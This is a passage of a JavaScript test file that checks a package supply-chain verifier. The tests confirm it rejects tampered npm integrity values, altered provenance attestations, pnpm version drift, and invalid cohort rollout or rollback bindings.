  const calls = [];
  const reader = f.adapters.readPublishedPackage;
  await verifyDocsCohortEvidence(f.registry, registrySchema, f.record.cohort_id, {
    ...f.adapters,
    readPublishedPackage: async (entry, paths) => {
      calls.push([entry.name, paths]);
      return reader(entry, paths);
    },
  });
  assert.equal(calls.filter(([, paths]) => paths.includes("package.json")).length, 5);
  assert.equal(
    calls.find(([, paths]) => paths.includes("assets/catalog.json"))[0],
    "@agent-teams/docs-protocol-agent-teams",
  );
  const original = f.adapters.readPublishedPackage;
  await assert.rejects(
    verifyDocsCohortEvidence(f.registry, registrySchema, f.record.cohort_id, {
      ...f.adapters,
      readPublishedPackage: async (entry, paths) => {
        const files = await original(entry, paths);
        if (entry.name === "@agent-teams/engineering-foundation")
          files.set("package.json", Buffer.from("{}"));
        return files;
      },
    }),
    /exact declared Cohort dependency edges/u,
  );
});

test("generation3 rejects empty rollback, unknown origins, physical runtime and closure domain drift", async () => {
  for (const [mutate, expected] of [
    [
      (r) => {
        r.rollback_to = [];
      },
      /rollback_to must NOT have fewer|rollback target/u,
    ],
    [
      (r) => {
        r.upgrade_from = ["docs-unknown-origin"];
        r.rollback_to = ["docs-unknown-origin"];
      },
      /unknown migration/u,
    ],
    [
      (r) => {
        r.runtime.qualification_runtime.node_version = "24.21.0";
      },
      /JSON Schema|qualification tuple/u,
    ],
    [
      (r) => {
        r.policy_identity.version = "2.0.0";
      },
      /JSON Schema|policy identity/u,
    ],
  ]) {
    const f = cohortV2EvidenceFixture(3);
    mutate(f.record);
    f.record.record_digest = cohortRecordDigest(f.record);
    await assert.rejects(
      verifyChangedDocsCohortEvidence(f.previous, f.registry, registrySchema, f.adapters),
      expected,
    );
  }
  const f = cohortV2EvidenceFixture(3);
  const mixed = structuredClone(f.closure);
  mixed.authority.domain = "agent-teams.docs-runtime-closure/v1";
  await assert.rejects(
    verifyDocsCohortEvidence(f.registry, registrySchema, f.record.cohort_id, {
      ...f.adapters,
      resolveRuntimeClosure: async () => mixed,
    }),
    /runtime closure differs/u,
  );
  await assert.rejects(
    resolvePublishedRuntimeClosure(
      f.record.packages,
      async () => {
        throw new Error("must not execute for an unknown generation");
      },
      { cohortGeneration: 4, pnpmBinary: "/trusted/pnpm-v2" },
    ),
    /generation must/u,
  );
});

test("generation3 rejects unqualified origins, altered registry integrity and signed source provenance", async () => {
  const f = cohortV2EvidenceFixture(3),
    origin = f.previous.cohorts.at(-1).cohort_id;
  const unqualified = structuredClone(f.registry);
  unqualified.events = unqualified.events.filter(
    (event) => !(event.cohort_id === origin && event.state === "QUALIFIED"),
  );
  for (const [index, event] of unqualified.events.entries()) {
    event.sequence = index + 1;
    event.previous_event_digest = index ? unqualified.events[index - 1].event_digest : null;
    event.event_digest = cohortEventDigest(event);
  }
  assert.throws(
    () => validateDocsQualifiedCohorts(unqualified, registrySchema, { asOf: f.adapters.asOf }),
    /not an explicitly QUALIFIED/u,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(f.registry, registrySchema, f.record.cohort_id, {
      ...f.adapters,
      npmView: async (specifier) => {
        const metadata = await f.adapters.npmView(specifier);
        return { ...metadata, dist: { ...metadata.dist, integrity: `sha512-${"B".repeat(86)}==` } };
      },
    }),
    /registry integrity differs/u,
  );
  const altered = (bundle) => {
    const statement = JSON.parse(Buffer.from(bundle.bundle.dsseEnvelope.payload, "base64"));
    statement.predicate.buildDefinition.resolvedDependencies[0].digest.gitCommit = "9".repeat(40);
    bundle.bundle.dsseEnvelope.payload = Buffer.from(JSON.stringify(statement)).toString("base64");
    return bundle;
  };
  await assert.rejects(
    verifyDocsCohortEvidence(f.registry, registrySchema, f.record.cohort_id, {
      ...f.adapters,
      verifySignatures: async () =>
        (await f.adapters.verifySignatures()).map((audit) => ({
          ...audit,
          attestationBundles: audit.attestationBundles.map(altered),
        })),
      fetchJson: async (url) => ({
        attestations: (await f.adapters.fetchJson(url)).attestations.map(altered),
      }),
    }),
    /provenance source commit differs/u,
  );
});

test("generation3 lock-only resolver preserves the three-root pnpm11.20 closure contract", async () => {
  const f = cohortV2EvidenceFixture(3);
  let roots;
  const closure = await resolvePublishedRuntimeClosure(
    f.record.packages,
    async (program, args, options) => {
      assert.equal(program, "/trusted/pnpm-v2");
      if (args[0] === "--version") return { stdout: "11.20.0\n", stderr: "" };
      roots = JSON.parse(await readFile(join(options.cwd, "package.json"), "utf8"));
      await writeFile(join(options.cwd, "pnpm-lock.yaml"), YAML.stringify(f.lock));
      assert.ok(
        ["--lockfile-only", "--ignore-scripts", "--ignore-pnpmfile", "--ignore-workspace"].every(
          (flag) => args.includes(flag),
        ),
      );
      return { stdout: "", stderr: "" };
    },
    {
      cohortGeneration: 3,
      selectedPolicyIdentity: f.record.policy_identity,
      pnpmBinary: "/trusted/pnpm-v2",
    },
  );
  assert.equal(roots.packageManager, "pnpm@11.20.0");
  assert.equal(Object.keys(roots.devDependencies).length, 3);
  assert.deepEqual(closure, f.closure);
});

for (const [policyVersion, pnpmVersion] of [
  ["3.3.0", "11.28.10"],
  ["3.4.0", "12.31.0"],
]) {
  test(`policy ${policyVersion} closure executes physical pnpm ${pnpmVersion} with a distinct v2 normalized label`, async () => {
    const f = cohortV2EvidenceFixture(3);
    const resolverOptions = {
      cohortGeneration: 3,
      selectedPolicyIdentity: { ...f.record.policy_identity, version: policyVersion },
      pnpmBinary: "/trusted/pnpm-current",
    };
    let versions = 0;
    let installs = 0;
    const closure = await resolvePublishedRuntimeClosure(
      f.record.packages,
      async (program, args, options) => {
        assert.equal(program, "/trusted/pnpm-current");
        if (args[0] === "--version") {
          versions += 1;
          if (versions > 1) {
            const manifest = JSON.parse(await readFile(join(options.cwd, "package.json"), "utf8"));
            assert.equal(manifest.packageManager, `pnpm@${pnpmVersion}`);
            assert.match(
              await readFile(join(options.cwd, ".npmrc"), "utf8"),
              /^manage-package-manager-versions=false$/mu,
            );
          }
          return { stdout: `${pnpmVersion}\n`, stderr: "" };
        }
        installs += 1;
        assert.ok(
          ["--lockfile-only", "--ignore-scripts", "--ignore-pnpmfile", "--ignore-workspace"].every(
            (flag) => args.includes(flag),
          ),
        );
        await writeFile(join(options.cwd, "pnpm-lock.yaml"), YAML.stringify(f.lock));
        return { stdout: "", stderr: "" };
      },
      resolverOptions,
    );
    assert.equal(versions, 3);
    assert.equal(installs, 1);
    assert.equal(closure.authority.package_manager, "pnpm@11.20.0");
    assert.deepEqual(closure, f.closure);
    // Synthetic lock equality is not evidence that real CLI outputs are equal.
    // Reject a historical binary or project-induced/late physical version drift.
    for (const driftAt of [1, 2, 3]) {
      let versionCalls = 0;
      let installCalls = 0;
      await assert.rejects(
        resolvePublishedRuntimeClosure(
          f.record.packages,
          async (_program, args, options) => {
            if (args[0] === "--version") {
              versionCalls += 1;
              return {
                stdout: versionCalls === driftAt ? "11.20.0\n" : `${pnpmVersion}\n`,
                stderr: "",
              };
            }
            installCalls += 1;
            await writeFile(join(options.cwd, "pnpm-lock.yaml"), YAML.stringify(f.lock));
            return { stdout: "", stderr: "" };
          },
          resolverOptions,
        ),
        /pnpm binary version is not exact|patched pnpm version drifted/u,
      );
      assert.equal(installCalls, driftAt === 3 ? 1 : 0);
    }
    await assert.rejects(
      resolvePublishedRuntimeClosure(
        f.record.packages,
        async () => {
          throw new Error("must reject before execution");
        },
        { ...resolverOptions, selectedPolicyIdentity: undefined },
      ),
      /policy identity/u,
    );
  });
}

test("policy schema and governance preserve observed2 through desired3 then truthful rollback2", async () => {
  const f = cohortV2EvidenceFixture(3),
    schema = await loadJson("governance/docs-protocol-policy-v2.schema.json");
  for (const [state, hour] of [
    ["VERIFIED", "03"],
    ["QUALIFIED", "04"],
  ]) {
    const event = {
      ...structuredClone(f.registry.events.at(-1)),
      sequence: f.registry.events.length + 1,
      state,
      effective_at: `2026-08-19T${hour}:00:00Z`,
      previous_event_digest: f.registry.events.at(-1).event_digest,
    };
    event.event_digest = cohortEventDigest(event);
    f.registry.events.push(event);
  }
  const policy = policyWithoutLiveCohortBindings();
  // Counts and producer/inventory metadata retain the real current policy shape.
  policy.admission.expected_repository_count = policy.repositories.filter(
    (row) => row.repository_lifecycle === "active",
  ).length;
  policy.admission.owned_repository_count = policy.repositories.filter(
    (row) =>
      row.repository_lifecycle === "active" && row.governance_ownership === "organization_owned",
  ).length;
  const row = policy.repositories.find((row) => row.repository === "agent-teams-ai/agent-runtime");
  const origin = f.previous.cohorts.at(-1),
    target = f.record;
  const coordinates = (record) => ({
    profile_schema_version: record.schemas.consumer_integration,
    cohort_schema_version: record.cohort_generation,
    managed_state_schema_version: record.schemas.managed_state,
    receipt_schema_version: record.schemas.qualification_receipt,
    execution_envelope_schema_version: 1,
    evidence_class:
      record.cohort_generation === 3
        ? "cohort-v3-supporting-canary"
        : "cohort-v2-supporting-canary",
  });
  const versions = (record) =>
    Object.fromEntries(
      record.packages.map(({ name, version }) => [
        name.slice("@agent-teams/".length).replaceAll("-", "_"),
        version,
      ]),
    );
  const bind = (observed, desired, status) => {
    Object.assign(row, {
      cohort_binding_status: status,
      desired_cohort_id: desired.cohort_id,
      desired_cohort_generation: desired.cohort_generation,
      observed_cohort_id: observed.cohort_id,
      observed_cohort_generation: observed.cohort_generation,
      observed_cohort_record_digest: observed.record_digest,
      observed_cohort_event_digest: f.registry.events.find(
        (event) => event.cohort_id === observed.cohort_id && event.state === "QUALIFIED",
      ).event_digest,
      exact_cohort_v2_packages: versions(observed),
      v3_qualification_coordinates: coordinates(desired),
      exact_package_version: observed.packages.find((p) => p.name === "@agent-teams/docs-protocol")
        .version,
      exact_foundation_version: observed.packages.find(
        (p) => p.name === "@agent-teams/engineering-foundation",
      ).version,
      reusable_workflow_revision: observed.reusable_workflow.revision,
      required_check_context: "docs-protocol / docs-protocol-check",
      observed_default_branch_evidence: defaultBranchEvidence(
        row.repository,
        row.qualification.observed_revision,
      ),
    });
  };
  const check = () => {
    validateDocsProtocolPolicy(policy, schema);
    validateDocsGovernanceReferences(f.registry, exceptions, policy, securityPolicy, {
      asOf: "2026-08-20T00:00:00Z",
    });
  };
  bind(origin, origin, "bound");
  assert.doesNotThrow(check);
  bind(origin, target, "rollout_pending");
  const observedVersions = structuredClone(row.exact_cohort_v2_packages);
  assert.doesNotThrow(check);
  assert.equal(row.observed_cohort_generation, 2);
  row.exact_cohort_v2_packages = versions(target);
  assert.throws(check, /five exact coordinates/u);
  row.exact_cohort_v2_packages = observedVersions;
  row.observed_cohort_generation = 3;
  assert.throws(check, /observed Cohort generation/u);
  row.observed_cohort_generation = 2;
  bind(target, target, "bound");
  assert.doesNotThrow(check);
  bind(target, origin, "rollout_pending");
  assert.doesNotThrow(check);
  assert.equal(row.observed_cohort_generation, 3);
  assert.equal(row.v3_qualification_coordinates.cohort_schema_version, 2);
  bind(origin, origin, "bound");
  assert.doesNotThrow(check);
});

function portableProducerAdapters(reconcile) {
  const record = cohort();
  const entry = record.packages[1];
  entry.version = "0.7.1";
  entry.provenance.registry_attestation_url =
    "https://registry.npmjs.org/-/npm/v1/attestations/@agent-teams%2fdocs-protocol@0.7.1";
  if (reconcile) entry.provenance.reconciliation = { workflow_run_attempt: 2, release_job_id: 777 };
  record.packages = [entry];
  const adapters = verifierAdapters(record);
  const view = adapters.npmView;
  adapters.npmView = async (specifier) => ({
    ...(await view(specifier)),
    name: entry.name,
    version: entry.version,
    engines: { node: ">=26.12.1 <27" },
  });
  const jobs = adapters.getWorkflowAttemptJobs;
  adapters.getWorkflowAttemptJobs = async (...args) =>
    (await jobs(...args)).map((job) => ({
      ...job,
      run_id: 123,
      conclusion: reconcile && args[2] === 1 ? "failure" : "success",
      steps: [
        {
          name: `Run actions/checkout@${"b".repeat(40)}`,
          status: "completed",
          conclusion: "success",
        },
        {
          name: `Run ${PORTABLE_PRODUCER_ACTION}`,
          status: "completed",
          conclusion: "success",
        },
      ],
    }));
  adapters.getLatestWorkflowRun = async () =>
    adapters.getWorkflowRun("agent-teams-ai/engineering-foundation", 123, 2);
  adapters.isCommitAncestor = async () => true;
  adapters.getRepositoryTree = async () => ({
    truncated: false,
    tree: [
      { path: ".changeset", type: "tree", mode: "040000" },
      { path: ".changeset/README.md", type: "blob", mode: "100644" },
      { path: ".changeset/config.json", type: "blob", mode: "100644" },
      ...[
        "scripts/public-docs-release-e2e.mjs",
        "scripts/public-docs-install-e2e.mjs",
        "scripts/registry-install-policy.mjs",
        "scripts/release-publish.mjs",
        "scripts/publishable-packages.mjs",
        "scripts/release-publish-registry-version.mjs",
      ].map((path) => ({ path, type: "blob", mode: "100644", sha: "b".repeat(40) })),
    ],
  });
  adapters.readRepositoryFile = async (_repo, path, revision) => {
    assert.ok(
      revision === "1".repeat(40) || revision === "3cdb6dae33772e3c8623432c5764da69bea5484a",
    );
    const files = {
      "package.json": {
        scripts: {
          "release:publish":
            "pnpm build && node scripts/release-publish.mjs && pnpm public-docs-release:e2e",
          "public-docs-release:e2e": "node scripts/public-docs-release-e2e.mjs",
        },
      },
      "packages/docs-protocol/package.json": { name: entry.name, version: entry.version },
      "packages/docs-protocol-mcp/package.json": {
        name: "@agent-teams/docs-protocol-mcp",
        version: "0.2.14",
      },
      "architecture/foundation/open-source-docs-release.json": {
        schemaVersion: 1,
        registry: "https://registry.npmjs.org/",
        packages: { cli: { name: entry.name }, mcp: { name: "@agent-teams/docs-protocol-mcp" } },
      },
      ".github/workflows/release.yml": {
        jobs: {
          release: {
            steps: [
              { uses: `actions/checkout@${"b".repeat(40)}` },
              {
                uses: PORTABLE_PRODUCER_ACTION,
                with: { publish: "pnpm release:publish" },
              },
            ],
          },
        },
      },
    };
    assert.ok(Object.hasOwn(files, path));
    return Buffer.from(JSON.stringify(files[path]));
  };
  return {
    entry,
    adapters,
    execute: () =>
      verifyPortableArtifact(
        { name: entry.name, version: entry.version, integrity: entry.integrity },
        {
          ...adapters,
          verifyPackage: (publication, audit) => verifyPackage(publication, adapters, audit),
        },
      ),
  };
}

test("portable artifact reuse invokes retained exact provenance and attempt verification", async () => {
  for (const reconciliation of [false, true]) {
    const fixture = portableProducerAdapters(reconciliation);
    const result = await fixture.execute();
    assert.equal(result.publication.provenance.workflow_run_attempt, 1);
    assert.equal(result.qualificationAttempt, reconciliation ? 2 : 1);
    assert.equal(
      result.publication.provenance.reconciliation?.release_job_id,
      reconciliation ? 777 : undefined,
    );
  }
});

test("portable reuse cannot weaken retained signature, protected source or run binding", async () => {
  for (const mutation of [
    (f) => {
      f.adapters.fetchJson = async () => ({ attestations: [] });
    },
    (f) => {
      f.adapters.getDefaultBranch = async () => ({ protected: false });
    },
    (f) => {
      f.adapters.isDefaultBranchAncestor = async () => false;
    },
    (f) => {
      const read = f.adapters.getWorkflowRun;
      f.adapters.getWorkflowRun = async (...args) => ({
        ...(await read(...args)),
        path: ".github/workflows/unqualified.yml",
      });
    },
    (f) => {
      const read = f.adapters.getWorkflowRun;
      f.adapters.getWorkflowRun = async (...args) => ({ ...(await read(...args)), run_attempt: 9 });
    },
    (f) => {
      const read = f.adapters.getWorkflowRun;
      f.adapters.getWorkflowRun = async (...args) => ({
        ...(await read(...args)),
        head_sha: "9".repeat(40),
      });
    },
  ]) {
    const fixture = portableProducerAdapters(true);
    mutation(fixture);
    await assert.rejects(fixture.execute());
  }
});
